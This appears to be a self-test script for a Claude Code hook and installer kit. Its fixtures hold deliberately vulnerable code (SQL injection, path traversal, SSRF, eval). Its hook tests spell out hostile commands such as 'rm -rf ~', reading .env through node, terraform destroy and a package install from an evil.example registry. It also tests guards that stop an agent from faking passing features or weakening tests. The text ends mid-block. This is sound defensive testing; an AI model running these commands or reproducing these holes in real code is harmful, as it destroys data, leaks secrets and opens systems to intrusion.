#!/usr/bin/env node
// Maintainer self-test for the Claude Code Max (ccm) kit, hooks and installer. ~1-2 min; network checks are skipped offline;
// browser checks need Playwright (project or global) and are reported NOT_RUN without it (never counted as passed).
// Usage: node scripts/selftest.mjs [--only gate,hook,...] [--no-browser]     Run it after editing anything in kit/ or scripts/.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync, spawn } from 'node:child_process';
import { fileURLToPath, pathToFileURL } from 'node:url';

const SKILL = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const S = path.join(SKILL, 'kit');
const imp = (f) => import(pathToFileURL(path.join(S, f)).href);
const { compress, combine, verdict, detectPM, PASS, FAIL, NOT_RUN } = await imp('_lib.mjs');
const { parseStep } = await imp('_flow.mjs');
const { packagesInCommand } = await imp('pkg.mjs');
const { parseCommand } = await imp('_shell.mjs');
const { redact, sensitivePath } = await imp('_secrets.mjs');
const { validate } = await imp('_features.mjs');
const argv = process.argv.slice(2);
const only = (argv[argv.indexOf('--only') + 1] || '').split(',').filter((x) => argv.includes('--only') && x);
const want = (s) => !only.length || only.includes(s);
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ultron-selftest-'));
let pass = 0; const failed = []; const notRun = [];
const run = (script, args, cwd, input, env = {}) => {
  const file = script.includes('/') ? path.join(SKILL, script) : path.join(S, script);
  const r = spawnSync(process.execPath, [file, ...args], { cwd, encoding: 'utf8', timeout: 180_000, input, env: { ...process.env, ULTRON_PKG_NO_CACHE: '1', ...env } });
  return { code: r.status, out: (r.stdout || '') + (r.stderr || '') };
};
const check = (name, cond, detail = '') => { if (cond) pass++; else failed.push(`${name}${detail ? ': ' + String(detail).slice(0, 400) : ''}`); };
const fixture = (name, files) => {
  const d = path.join(tmp, name);
  for (const [f, c] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(d, f)), { recursive: true }); fs.writeFileSync(path.join(d, f), c); }
  return d;
};
const git = (d, ...a) => spawnSync('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', ...a], { cwd: d, encoding: 'utf8' });
const node = JSON.stringify(process.execPath);
const FAKE_STRIPE = ['sk', 'live', '51HqLyjWDarjtT1zdp7dcXYZabcdef12'].join('_'); // built at runtime: no secret-like literal ships in the skill

// ---------- core: compress, verdicts, shell parser, secrets ----------
if (want('core')) {
  const log = ['progress 1', '⎯⎯⎯⎯⎯⎯', ...Array.from({ length: 40 }, (_, i) => `info line ${i}`), 'AssertionError: expected 4 to be 5', '- Expected', '+ Received', 'Tests 1 failed'].join('\n');
  const c = compress(log, { maxLines: 6 });
  check('compress keeps error + detail', c.some((l) => l.includes('AssertionError')) && c.some((l) => l.includes('Received')), c.join(' | '));
  check('compress drops decorative lines', !c.some((l) => l.includes('⎯')), c.join(' | '));
  check('verdict: any FAIL wins', combine([{ ...verdict(PASS), name: 'a' }, { ...verdict(FAIL), name: 'b' }]).state === FAIL);
  check('verdict: unavailable is NOT_RUN, never PASS', combine([{ ...verdict(PASS), name: 'a' }, { ...verdict(NOT_RUN, 'unavailable'), name: 'b' }]).state === NOT_RUN);
  check('verdict: only skipped = NOT_RUN(skipped)', combine([{ ...verdict(NOT_RUN, 'skipped'), name: 'a' }]).reason === 'skipped');
  const p = parseCommand('cd web && FOO=1 sudo -E timeout 30 pnpm run dev | tee log & echo $(cat .env)');
  check('shell: cd, env, wrappers, pipes, background, substitutions', p.segments.some((s) => s.argv[0] === 'pnpm' && s.cwd === 'web' && s.bounded && s.env.FOO === '1') && p.segments.some((s) => s.argv[0] === 'cat' && s.argv[1] === '.env'), JSON.stringify(p).slice(0, 300));
  check('shell: nested sh -c is unwrapped', parseCommand(`bash -c "rm -rf ~"`).segments.some((s) => s.argv[0] === 'rm' && s.argv.includes('~')));
  check('shell: heredoc is marked uncertain', parseCommand('cat <<EOF\nx\nEOF').uncertain);
  const r = redact(`token ${FAKE_STRIPE} and -----BEGIN PRIV\x41TE KEY-----\nabc\n-----END PRIVATE KEY----- DATABASE_PASSWORD=hunter22hunter`);
  check('secrets: redacts keys, PEM and env-style secrets', r.count === 3 && !r.text.includes(FAKE_STRIPE) && !r.text.includes('hunter22') && /REDACTED:stripe-key/.test(r.text), r.text);
  check('secrets: sensitive paths incl. nested/Windows, .env.example allowed', sensitivePath('apps/web/.env.production', '/p') && sensitivePath('C:\\Users\\a\\.ssh\\id_ed25519', '/p') && sensitivePath('~/.aws/credentials', '/p') && !sensitivePath('.env.example', '/p'));
}

// ---------- gate ----------
if (want('gate')) {
  const d = fixture('gate', {
    'package.json': JSON.stringify({ scripts: { test: `${node} -e "console.log('1 passed');process.exit(0)"`, build: `${node} -e "console.log('compiling');console.error('Error: Module not found: ./missing');process.exit(1)"` } }),
    'node_modules/.keep': '',
  });
  let r = run('gate.mjs', [], d);
  check('gate reports passed test then FAIL build', r.code === 1 && /passed test/.test(r.out) && /FAIL build/.test(r.out) && /Module not found/.test(r.out) && /gate: FAIL/.test(r.out), r.out);
  r = run('gate.mjs', ['--fast'], d);
  check('gate --fast: build NOT_RUN(skipped), verdict PASS', r.code === 0 && /build\(skipped\)/.test(r.out) && /gate: PASS/.test(r.out), r.out);
  r = run('gate.mjs', ['--json', '--fast'], d);
  let j = null; try { j = JSON.parse(r.out.trim().split('\n').pop()); } catch {}
  check('gate --json gives verdict + steps', j && j.verdict.state === PASS && j.steps.some((s) => s.name === 'test' && s.state === PASS), r.out);
  r = run('gate.mjs', [], fixture('gate-empty', { 'README.md': '# x' }));
  check('gate with nothing to run is NOT_RUN(not_applicable), exit 2 (never a silent green)', r.code === 2 && /NOT_RUN\(not_applicable\)/.test(r.out), r.out);
  r = run('gate.mjs', ['--fast'], fixture('gate-notests', { 'package.json': JSON.stringify({ scripts: { test: `${node} -e "console.log('No test files found');process.exit(1)"` } }), 'node_modules/.keep': '' }));
  check('gate: empty test suite is NOT_RUN(empty), exit 2 (not PASS)', r.code === 2 && /NOT_RUN test \(empty/.test(r.out), r.out);
  r = run('gate.mjs', ['--fast'], fixture('gate-missing', { 'package.json': JSON.stringify({ scripts: { test: 'vitest-not-installed-xyz run' } }) }));
  check('gate: missing tool is NOT_RUN(unavailable), exit 2', r.code === 2 && /unavailable/.test(r.out), r.out);
  r = run('gate.mjs', ['--fast', '--timeout', '2'], fixture('gate-hang', { 'package.json': JSON.stringify({ scripts: { test: `${node} -e "setTimeout(()=>{},60000)"` } }), 'node_modules/.keep': '' }));
  check('gate: timeout kills the step and is NOT_RUN(inconclusive)', r.code === 2 && /inconclusive/.test(r.out), r.out);
  const pn = fixture('gate-pnpm', { 'package.json': JSON.stringify({ packageManager: 'pnpm@10.0.0', scripts: { test: 'x' } }), 'yarn.lock': '' });
  check('gate: packageManager field wins over lockfiles', detectPM(pn).pm === 'pnpm', JSON.stringify(detectPM(pn)));
  check('gate: lockfile detection (yarn)', detectPM(fixture('pm-yarn', { 'package.json': '{}', 'yarn.lock': '' })).pm === 'yarn');
}

// ---------- preflight ----------
if (want('preflight')) {
  const bad = fixture('pre-bad', {
    'package.json': JSON.stringify({ scripts: { dev: 'x' } }), 'README.md': '# x', '.gitignore': 'node_modules\n',
    'src/pay.ts': `const k = "${FAKE_STRIPE}";\nexport const q = (id: string) => db.query(\`select * from t where id = \${id}\`);\n`,
    'src/page.tsx': 'export default () => <div className="ml-4"><img src="/a.png" /><p>مرحبا بكم في المتجر</p></div>;\n',
    'src/api.js': "app.get('/f', (req, res) => res.sendFile(req.query.name));\napp.get('/p', async (req, res) => fetch(req.query.url));\n// ultron-ignore S8.eval: calculator input is validated by a grammar first\nconst v = eval(expr);\n",
    '.env': `STRIPE_KEY=${FAKE_STRIPE}\n`,
  });
  let r = run('preflight.mjs', [bad, '--no-deps'], bad);
  check('preflight finds secret in source (redacted evidence)', /FAIL S1\.secret .*secret in source/.test(r.out) && !r.out.includes(FAKE_STRIPE), r.out);
  check('preflight does not flag secrets inside .env itself', !/secret in source[^\n]*\.env\b/.test(r.out), r.out);
  check('preflight flags .env not ignored', /\.env not in \.gitignore/.test(r.out), r.out);
  check('preflight flags SQL template string', /SQL built from strings/.test(r.out), r.out);
  check('preflight flags path traversal + SSRF with confidence', /S3\.path \[high\/medium confidence\]/.test(r.out) && /S3\.ssrf/.test(r.out), r.out);
  check('preflight honors an inline suppression with a reason', !/S8\.eval/.test(r.out) && /1 suppressed/.test(r.out), r.out);
  check('preflight flags RTL + alt + missing dir', /physical spacing/.test(r.out) && /without alt/.test(r.out) && /no dir attribute/.test(r.out), r.out);
  check('preflight says it is not an audit + writes a report', /not a security audit/.test(r.out) && fs.existsSync(path.join(bad, '.ultron/reports/preflight.json')), r.out);
  check('preflight exits 1 on FAIL', r.code === 1);
  fs.mkdirSync(path.join(bad, '.claude/ultron'), { recursive: true });
  fs.writeFileSync(path.join(bad, '.claude/ultron/suppressions.json'), JSON.stringify([{ rule: 'S3', reason: 'short' }, { rule: 'S3.path', path: 'src/**', reason: 'files are served from a fixed public dir' }]));
  r = run('preflight.mjs', [bad, '--no-deps'], bad);
  check('preflight: short-reason suppression rejected, scoped one applied', /suppression #1 \(S3\) ignored/.test(r.out) && !/S3\.path/.test(r.out) && /S3\.ssrf/.test(r.out), r.out);
  const good = fixture('pre-good', {
    'package.json': JSON.stringify({ scripts: { dev: 'x' } }), 'README.md': '# x', '.gitignore': '.env*\n!.env.example\n',
    '.env.example': 'DATABASE_URL=\n', 'src/db.ts': 'export const url = process.env.DATABASE_URL;\n',
    'src/page.tsx': 'export default () => <html dir="rtl" lang="ar"><body className="ms-4">مرحبا بكم في المتجر</body></html>;\n',
  });
  r = run('preflight.mjs', [good, '--no-deps'], good);
  check('preflight clean project passes', r.code === 0 && /PASS 0 fail/.test(r.out), r.out);
  const hal = fixture('pre-hallucinated', { 'package.json': JSON.stringify({ scripts: { dev: 'x' }, dependencies: { 'zz-ultron-surely-not-a-real-package-91x': '^1.0.0' } }), 'README.md': '#', '.gitignore': '.env*\n' });
  r = run('preflight.mjs', [hal], hal);
  if (/NOT verified|registry unreachable/.test(r.out)) { notRun.push('preflight registry check (offline)'); check('preflight offline: deps reported NOT verified, not ok', /NOT verified/.test(r.out), r.out); }
  else check('preflight flags a dependency that does not exist (hallucinated)', /S6\.dep-missing/.test(r.out) && r.code === 1, r.out);
  r = run('preflight.mjs', [hal], hal, '', { ULTRON_REGISTRY_NPM: 'http://127.0.0.1:9/' });
  check('preflight with registry unreachable says NOT verified (never ok)', /NOT verified/.test(r.out) && !/deps checked 1 ·/.test(r.out.replace(/NOT verified[^\n]*/, '')), r.out);
}

// ---------- map, stack ----------
if (want('map')) {
  const d = fixture('map', {
    'tsconfig.json': '{ // comment\n "compilerOptions": { "paths": { "@/*": ["./src/*"] }, }\n}',
    'src/app/page.tsx': 'import { total } from "@/lib/cart";\nexport default function Page() { return total(); }\n',
    'src/app/api/orders/route.ts': 'export async function POST() {}\nexport function GET() {}\n',
    'src/lib/cart.ts': 'export function total() { return process.env.TAX_RATE; }\n',
    'src/lib/unused.ts': 'export const x = 1;\n',
    'prisma/schema.prisma': 'model Order {\n  id String @id\n  total Int\n}\n',
  });
  const r = run('map.mjs', [d], d);
  const m = fs.readFileSync(path.join(d, 'PROJECT_MAP.md'), 'utf8');
  check('map resolves tsconfig alias', /\| src\/lib\/cart\.ts \|[^\n]*src\/app\/page\.tsx/.test(m), m);
  check('map finds orphan', /unused\.ts[^\n]*ORPHAN/.test(m) && !/page\.tsx[^\n]*ORPHAN/.test(m), m);
  check('map lists routes, models, env', /\/api\/orders \[POST,GET\]/.test(m) && /- Order: id, total/.test(m) && /TAX_RATE/.test(m), m);
  fs.writeFileSync(path.join(d, 'PROJECT_MAP.md'), m.replace('- Known issues:', '- Known issues: cart rounding bug'));
  run('map.mjs', [d], d);
  check('map keeps Notes across runs', fs.readFileSync(path.join(d, 'PROJECT_MAP.md'), 'utf8').includes('cart rounding bug'));
  check('map prints one summary line', r.out.trim().split('\n').length === 1, r.out);
  const s = fixture('stack', {
    'package.json': JSON.stringify({ dependencies: { react: '19.0.0', 'react-dom': '19.1.0', prisma: '8.0.0-rc.1' } }),
    'node_modules/react/package.json': '{"version":"19.0.0"}', 'node_modules/react-dom/package.json': '{"version":"19.1.0"}',
    'node_modules/prisma/package.json': '{"version":"8.0.0-rc.1"}',
  });
  const r2 = run('stack.mjs', [s], s);
  check('stack flags sibling mismatch', /MISMATCH react@19\.0\.0 vs react-dom@19\.1\.0/.test(r2.out), r2.out);
  check('stack flags prerelease', /PRERELEASE prisma@8\.0\.0-rc\.1/.test(r2.out), r2.out);
}

// ---------- smoke (tiny real HTTP server) ----------
if (want('smoke')) {
  const server = `const http=require('http');http.createServer((q,s)=>{
    if(q.url==='/')return s.writeHead(200,{'content-type':'text/html'}),s.end('<html lang="ar" dir="rtl"><head><title>t</title></head><body>مرحبا بكم</body></html>');
    if(q.url==='/api/health')return s.writeHead(200,{'content-type':'application/json'}),s.end('{"ok":true}');
    if(q.url==='/admin')return s.writeHead(302,{location:'/login'}),s.end();
    if(q.url==='/login')return s.writeHead(200,{'content-type':'text/html'}),s.end('<html lang="en"><title>l</title><body>login</body></html>');
    if(q.url==='/me')return s.writeHead(401),s.end('no');
    if(q.url==='/old')return s.writeHead(301,{location:'/'}),s.end();
    if(q.url==='/boom'){console.error('Error: database exploded password=hunter2hunter2');return s.writeHead(500),s.end('fail');}
    s.writeHead(404);s.end('nf');}).listen(process.env.PORT,()=>console.log('ready on http://localhost:'+process.env.PORT));`;
  const d = fixture('smoke', { 'server.js': server, 'package.json': JSON.stringify({ scripts: { dev: 'node server.js' } }) });
  let r = run('smoke.mjs', [d, '--routes', '/,/api/health'], d);
  check('smoke passes healthy routes + 404 check', r.code === 0 && /PASS GET \/ 200/.test(r.out) && /smoke: PASS/.test(r.out), r.out);
  r = run('smoke.mjs', [d, '--routes', '/,/boom'], d);
  check('smoke fails 500 and shows server error (redacted)', r.code === 1 && /FAIL GET \/boom 500/.test(r.out) && /database exploded/.test(r.out) && !/hunter2hunter2/.test(r.out), r.out);
  check('smoke server log on disk is redacted', !fs.readFileSync(path.join(d, '.ultron/logs/smoke-server.log'), 'utf8').includes('hunter2hunter2'));
  r = run('smoke.mjs', [d, '--routes', '/missing=404'], d);
  check('smoke accepts expected status', r.code === 0 && /PASS GET \/missing 404/.test(r.out), r.out);
  r = run('smoke.mjs', [d, '--routes', '/admin,/me,/old'], d);
  check('smoke classifies protected routes (redirect to login, 401)', /PROTECTED GET \/admin 302->\/login/.test(r.out) && /PROTECTED GET \/me 401/.test(r.out), r.out);
  check('smoke warns on an unexpected redirect', /WARN GET \/old 301->\//.test(r.out), r.out);
  const ex = fixture('smoke-express', { 'app.js': "app.get('/api/health', h);\napp.get('/u/:id', h);\napp.post('/api/x', h);\n", 'server.js': server, 'package.json': JSON.stringify({ scripts: { dev: 'node server.js' } }) });
  r = run('smoke.mjs', [ex], ex);
  check('smoke discovers Express GET routes; dynamic ones NOT_RUN and listed', r.code === 0 && /PASS GET \/api\/health/.test(r.out) && /NOT_RUN 1 dynamic route/.test(r.out) && /partial/.test(r.out) && !/api\/x/.test(r.out), r.out);
  fs.writeFileSync(path.join(ex, '.ultron-cfg.json'), '');
  fs.mkdirSync(path.join(ex, '.claude/ultron'), { recursive: true }); fs.writeFileSync(path.join(ex, '.claude/ultron/config.json'), JSON.stringify({ smoke: { routes: { params: { '/u/:id': ['/api/health'] } } } }));
  r = run('smoke.mjs', [ex], ex);
  check('smoke tests dynamic routes with configured params', !/NOT_RUN 1 dynamic/.test(r.out) && /\/u\/:id/.test(r.out), r.out);
  const dead = fixture('smoke-dead', { 'package.json': JSON.stringify({ scripts: { dev: `${node} -e "console.error('Error: port in use');process.exit(1)"` } }) });
  r = run('smoke.mjs', [dead], dead);
  check('smoke reports a server that dies', r.code === 1 && /not reachable/.test(r.out) && /port in use/.test(r.out), r.out);
  r = run('smoke.mjs', [fixture('smoke-none', { 'README.md': '#' })], tmp);
  check('smoke with no way to start is NOT_RUN (exit 2), not FAIL', r.code === 2 && /NOT_RUN/.test(r.out), r.out);
}

// ---------- flow parser + pkg parsing (offline) ----------
if (want('flow')) {
  const k = (x) => parseStep(x);
  check('flow parses UI steps', k('goto /cart').verb === 'goto' && k('fill "Phone" = 0555').value === '0555' && k('click "Buy now"').target === '"Buy now"' && k('expect no "Error"').verb === 'expect-no' && k('expect count css:.row = 3').value === 3);
  check('flow parses HTTP steps', (() => { const h = k('POST /api/orders {"a":1} -> 201 contains "id"'); return h.kind === 'http' && h.method === 'POST' && h.status === 201 && h.contains === 'id' && h.body === '{"a":1}'; })());
  check('flow parses v5 steps', k('expect json $.items.length = 2').verb === 'json' && k('expect header content-type contains json').verb === 'header' && k('accept dialog "Delete?"').verb === 'arm-dialog' && k('expect url /^\\/orders\\/\\d+/').verb === 'expect-url' && k('upload "File" = a.pdf').verb === 'upload' && k('expect request POST /api/orders -> 201').status === 201 && k('storage local k = v').verb === 'storage-set' && k('open tab /x').verb === 'open-tab');
  check('flow rejects nonsense', k('frobnicate the widget').kind === 'bad');
  const p = packagesInCommand('npm i -E zod@4 @types/node@22 ./local && npx -y create-next-app@latest app --ts; pip install "uvicorn[standard]==0.54" -r req.txt; npm create vite@latest x; uv add sqlmodel');
  const names = p.map((x) => x.name).join(',');
  check('pkg extracts packages from install commands', names === 'zod,@types/node,create-next-app,uvicorn,create-vite,sqlmodel', names);
  check('pkg sees --registry as a separate risk', packagesInCommand('npm i zod --registry https://evil.example').some((x) => x.registry));
}

// ---------- features contract ----------
if (want('features')) {
  const P = validate([{ id: 'F1', title: 'a', steps: ['goto /'], passes: false }, { id: 'F1', title: 'dup', steps: ['frobnicate'], passes: 'yes' }]);
  const msgs = P.map((x) => x.msg).join(' | ');
  check('features: duplicate id, bad step, bad passes detected', /duplicate/.test(msgs) && /cannot be parsed/.test(msgs) && /passes/.test(msgs), msgs);
  const C = validate([{ id: 'F1', title: 'a', steps: ['goto /'], passes: false, dependsOn: ['F2'] }, { id: 'F2', title: 'b', steps: ['goto /'], passes: false, dependsOn: ['F1'] }, { id: 'F3', title: 'c', steps: ['goto /'], passes: false, dependsOn: ['F9'] }]).map((x) => x.msg).join(' | ');
  check('features: dependency cycle and unknown dependency detected', /circular/.test(C) && /F9/.test(C), C);
}

// ---------- installer + hooks + feat ----------
if (want('install')) {
  const d = fixture('proj', {
    'package.json': JSON.stringify({ name: 'p', scripts: { dev: 'node server.js', test: 'vitest' } }), 'AGENTS.md': '# agents',
    'CLAUDE.md': '# My project\nAlways use pnpm.\n',
    '.claude/settings.json': JSON.stringify({ enabledPlugins: { x: true }, hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'echo theirs' }] }] } }),
    'features.json': JSON.stringify({ features: [{ id: 'F1', title: 'a', steps: ['GET /api/health -> 200'], passes: false, paths: ['server.js'] }, { id: 'F2', title: 'b', steps: ['goto /'], passes: false }, { id: 'F3', title: 'c', steps: ['GET /api/health -> 201 contains "ok"'], passes: false }] }),
    'server.js': "require('http').createServer((q,s)=>{ if(q.url==='/api/health'){s.writeHead(200,{'content-type':'application/json'});return s.end('{\"ok\":true}')} s.writeHead(404);s.end()}).listen(process.env.PORT)",
  });
  git(d, 'init', '-q'); git(d, 'add', '-A'); git(d, 'commit', '-q', '-m', 'init');
  let r = run('scripts/init.mjs', [d, '--dry-run'], d);
  check('init --dry-run writes nothing', /DRY RUN/.test(r.out) && !fs.existsSync(path.join(d, '.claude/ultron')) && git(d, 'status', '--porcelain').stdout.trim() === '', r.out);
  r = run('scripts/init.mjs', [d], d);
  const st = JSON.parse(fs.readFileSync(path.join(d, '.claude/settings.json'), 'utf8'));
  check('init installs kit + manifest', fs.existsSync(path.join(d, '.claude/ultron/hook.mjs')) && fs.existsSync(path.join(d, '.claude/ultron/config.json')) && fs.existsSync(path.join(d, '.claude/ultron/manifest.json')), r.out);
  check('init merges hooks and keeps foreign settings', st.enabledPlugins.x === true && st.hooks.PreToolUse.some((g) => g.hooks.some((h) => h.command === 'echo theirs')) && st.hooks.Stop && st.hooks.SessionStart, JSON.stringify(st).slice(0, 300));
  r = run('scripts/init.mjs', [d, '--update'], d);
  const st2 = JSON.parse(fs.readFileSync(path.join(d, '.claude/settings.json'), 'utf8'));
  check('init is idempotent (no duplicate hooks, nothing written)', st2.hooks.PreToolUse.length === 3 && st2.hooks.Stop.length === 1 && /already up to date/.test(r.out), r.out);
  const cm = fs.readFileSync(path.join(d, 'CLAUDE.md'), 'utf8');
  check('init CLAUDE.md: @AGENTS.md first, user lines kept, one ultron block', cm.startsWith('@AGENTS.md') && cm.includes('Always use pnpm.') && (cm.match(/ultron:start/g) || []).length === 1, cm.slice(0, 200));
  check('init agents + gitignore', fs.existsSync(path.join(d, '.claude/agents/ultron-qa.md')) && /\.ultron\//.test(fs.readFileSync(path.join(d, '.gitignore'), 'utf8')));
  fs.appendFileSync(path.join(d, '.claude/ultron/q.mjs'), '\n// local tweak\n');
  r = run('scripts/init.mjs', [d, '--update'], d);
  check('init --update keeps a kit file you edited', /kept your edited \.claude\/ultron\/q\.mjs/.test(r.out) && fs.readFileSync(path.join(d, '.claude/ultron/q.mjs'), 'utf8').includes('local tweak'), r.out);
  const bak = fs.readFileSync(path.join(d, '.claude/ultron/q.mjs'), 'utf8');
  r = run('scripts/init.mjs', [d, '--update', '--force'], d, '', { ULTRON_INIT_FAIL_AT: '.claude/ultron/q.mjs' });
  check('init rolls back every file when a write fails', r.code === 1 && /rolled back/.test(r.out) && fs.readFileSync(path.join(d, '.claude/ultron/q.mjs'), 'utf8') === bak, r.out);
  const js = fixture('jsonc', { '.claude/settings.json': '{\n // mine\n "hooks": {}\n}\n' });
  r = run('scripts/init.mjs', [js], js);
  check('init refuses to rewrite a settings.json with comments (no changes)', r.code === 1 && /comments/.test(r.out) && !fs.existsSync(path.join(js, '.claude/ultron')), r.out);
  r = run('scripts/init.mjs', [os.homedir()], tmp);
  check('init refuses the home folder', r.code === 1 && /REFUSED/.test(r.out), r.out);

  const H = (mode, obj, env = {}) => run('hook.mjs', [mode], d, JSON.stringify(obj), { CLAUDE_PROJECT_DIR: d, ...env });
  const dec = (r) => { try { return JSON.parse(r.out).hookSpecificOutput.permissionDecision; } catch { return 'none'; } };
  check('hook denies foreground dev server', dec(H('pre-bash', { tool_input: { command: 'npm run dev' } })) === 'deny');
  check('hook allows background dev server', dec(H('pre-bash', { tool_input: { command: 'npm run dev', run_in_background: true } })) === 'none');
  check('hook denies vitest watch via npm test', dec(H('pre-bash', { tool_input: { command: 'npm test' } })) === 'deny');
  check('hook denies reading .env, allows .env.example', dec(H('pre-bash', { tool_input: { command: 'cat .env' } })) === 'deny' && dec(H('pre-bash', { tool_input: { command: 'cat .env.example' } })) === 'none');
  check('hook denies secrets read through interpreters', dec(H('pre-bash', { tool_input: { command: `node -e "console.log(require('fs').readFileSync('.env','utf8'))"` } })) === 'deny');
  check('hook asks before force push / rm -rf ~ / terraform destroy', ['git push -f origin main', 'rm -rf ~', 'cd infra && terraform destroy -auto-approve'].every((c) => dec(H('pre-bash', { tool_input: { command: c } })) === 'ask'));
  check('hook approval text is scoped to one command', /single command only/.test(H('pre-bash', { tool_input: { command: 'git reset --hard HEAD~3' } }).out));
  check('hook leaves normal commands alone', dec(H('pre-bash', { tool_input: { command: 'git status && ls -la' } })) === 'none');
  check('hook denies writing features.json through the shell', dec(H('pre-bash', { tool_input: { command: `sed -i 's/"passes": false/"passes": true/' features.json` } })) === 'deny');
  const feats = JSON.parse(fs.readFileSync(path.join(d, 'features.json'), 'utf8'));
  const cheat = JSON.parse(JSON.stringify(feats)); cheat.features[0].passes = true;
  check('hook blocks hand-marking a feature passing', dec(H('pre-file', { tool_name: 'Write', tool_input: { file_path: path.join(d, 'features.json'), content: JSON.stringify(cheat) } })) === 'deny');
  const del = JSON.parse(JSON.stringify(feats)); del.features.pop();
  check('hook blocks deleting a feature', dec(H('pre-file', { tool_name: 'Write', tool_input: { file_path: path.join(d, 'features.json'), content: JSON.stringify(del) } })) === 'deny');
  check('hook blocks malformed features.json', dec(H('pre-file', { tool_name: 'Write', tool_input: { file_path: path.join(d, 'features.json'), content: '{"features": [' } })) === 'deny');
  const addf = JSON.parse(JSON.stringify(feats)); addf.features.push({ id: 'F4', title: 'd', steps: ['goto /'], passes: false });
  const ar = H('pre-file', { tool_name: 'Write', tool_input: { file_path: path.join(d, 'features.json'), content: JSON.stringify(addf) } });
  check('hook allows adding a failing feature', dec(ar) === 'none', ar.out);
  check('hook denies reading lockfile, allows package docs', dec(H('pre-file', { tool_name: 'Read', tool_input: { file_path: path.join(d, 'package-lock.json') } })) === 'deny' && dec(H('pre-file', { tool_name: 'Read', tool_input: { file_path: path.join(d, 'node_modules/next/dist/docs/x.md') } })) === 'none');
  r = H('post-edit', { tool_name: 'Edit', tool_input: { file_path: path.join(d, 'a.test.ts'), old_string: 'it("x", () => { expect(1).toBe(1); expect(2).toBe(2); })', new_string: 'it.skip("x", () => { expect(1).toBe(1); })' } });
  check('hook flags weakened test (exit 2)', r.code === 2 && /skipped/.test(r.out) && /assertions went from 2 to 1/.test(r.out), r.out);
  check('hook stays quiet on clean edits', H('post-edit', { tool_name: 'Write', tool_input: { file_path: path.join(d, 'a.ts'), content: 'export const a = 1;' } }).code === 0);
  const big = 'compiling...\n'.repeat(400) + 'Error: Module not found: ./missing\n';
  r = H('post-bash', { tool_input: { command: 'npm run build' }, tool_response: { stdout: big, stderr: '', interrupted: false, isImage: false } });
  let up = null; try { up = JSON.parse(r.out).hookSpecificOutput.updatedToolOutput; } catch {}
  check('hook compresses noisy output and keeps the error', up && up.stdout.length < 800 && /Module not found/.test(up.stdout) && /full log/.test(up.stdout), r.out.slice(0, 300));
  r = H('post-bash', { tool_input: { command: 'printenv' }, tool_response: { stdout: `STRIPE=${FAKE_STRIPE}\n`, stderr: '', interrupted: false, isImage: false } });
  check('hook redacts secrets in tool output', r.out.includes('REDACTED') && !r.out.includes(FAKE_STRIPE), r.out);
  r = H('pre-bash', '{not json');
  check('hook rejects invalid input visibly (exit 1, logged)', r.code === 1 && fs.existsSync(path.join(d, '.ultron/logs/hooks.jsonl')), r.out);
  r = H('session', { source: 'compact' });
  check('hook session prints status + compact note', /Features 0\/3 verified/.test(r.out) && /compacted/.test(r.out), r.out);
  r = run('feat.mjs', ['check'], d);
  check('feat check validates features.json', r.code === 0 && /OK 3 features checked/.test(r.out), r.out);
  r = run('flow.mjs', ['F1'], d);
  check('flow runs HTTP steps without a browser', r.code === 0 && /PASS F1/.test(r.out), r.out);
  r = run('preflight.mjs', [d, '--no-deps'], d);
  check('preflight ignores the harness itself (.claude/)', !/\.claude\//.test(r.out.replace(/\.ultron\/reports[^\n]*/g, '')), r.out);
  r = run('flow.mjs', ['F3'], d);
  check('flow fails on a wrong status and says why', r.code === 1 && /FAIL F3 at step 1/.test(r.out) && /expected HTTP 201, got 200/.test(r.out), r.out);
  r = run('feat.mjs', ['done', 'F3', '--skip-gate'], d);
  check('feat done refuses when acceptance steps fail', /REFUSED F3/.test(r.out) && JSON.parse(fs.readFileSync(path.join(d, 'features.json'), 'utf8')).features[2].passes === false, r.out);
  r = run('feat.mjs', ['done', 'F1'], d);
  check('feat done refuses when the gate cannot run (NOT_RUN is not PASS)', /REFUSED F1 - gate is NOT_RUN/.test(r.out) && JSON.parse(fs.readFileSync(path.join(d, 'features.json'), 'utf8')).features[0].passes === false, r.out);
  const commits = git(d, 'rev-list', '--count', 'HEAD').stdout.trim();
  r = run('feat.mjs', ['done', 'F1', '--skip-gate'], d);
  const fj = JSON.parse(fs.readFileSync(path.join(d, 'features.json'), 'utf8')).features[0];
  check('feat done --skip-gate verifies honestly (gate recorded as skipped)', /DONE F1 · gate NOT_RUN\(skipped/.test(r.out) && fj.passes === true && /skipped/.test(fj.evidence.gate), r.out);
  check('feat done never commits by default', git(d, 'rev-list', '--count', 'HEAD').stdout.trim() === commits);
  r = run('feat.mjs', ['list'], d);
  check('feat list shows verified + gate skipped', /\[x\] F1 .*gate was SKIPPED/.test(r.out), r.out);
  fs.appendFileSync(path.join(d, 'server.js'), '\n// changed\n');
  r = run('feat.mjs', ['list'], d);
  check('feature becomes STALE when its covered files change', /\[~\] F1 .*STALE: covered files changed since verification: server\.js/.test(r.out), r.out);
  r = run('feat.mjs', ['verify', 'F1', '--skip-gate'], d);
  check('feat verify refreshes evidence', /DONE F1/.test(r.out) && /\[x\] F1/.test(run('feat.mjs', ['list'], d).out), r.out);
  const t = JSON.parse(fs.readFileSync(path.join(d, 'features.json'), 'utf8')); t.features[2].passes = true; fs.writeFileSync(path.join(d, 'features.json'), JSON.stringify(t));
  r = run('feat.mjs', ['list'], d);
  check('hand-edited "passes": true is detected (UNVERIFIED), whatever tool made the edit', /\[\?\] F3 .*UNVERIFIED/.test(r.out) && r.code === 1, r.out);
  r = H('stop', { stop_hook_active: false, last_assistant_message: 'Done.' });
  check('stop hook blocks while a feature is marked passing without evidence', /"decision":\s*"block"/.test(r.out) && /F3/.test(r.out), r.out);
  t.features[2].passes = false; fs.writeFileSync(path.join(d, 'features.json'), JSON.stringify(t));
  fs.writeFileSync(path.join(d, 'server.js'), "require('http').createServer((q,s)=>{s.writeHead(500);s.end('x')}).listen(process.env.PORT)");
  r = run('flow.mjs', ['--passed'], d);
  const reg = JSON.parse(fs.readFileSync(path.join(d, 'features.json'), 'utf8')).features[0];
  check('regression run marks the failing feature, keeps evidence, names changed files', r.code === 1 && /REGRESSION recorded: F1/.test(r.out) && reg.passes === false && /\[!\] F1 .*REGRESSED/.test(run('feat.mjs', ['list'], d).out), r.out);
  r = run('scripts/init.mjs', [d, '--uninstall'], d);
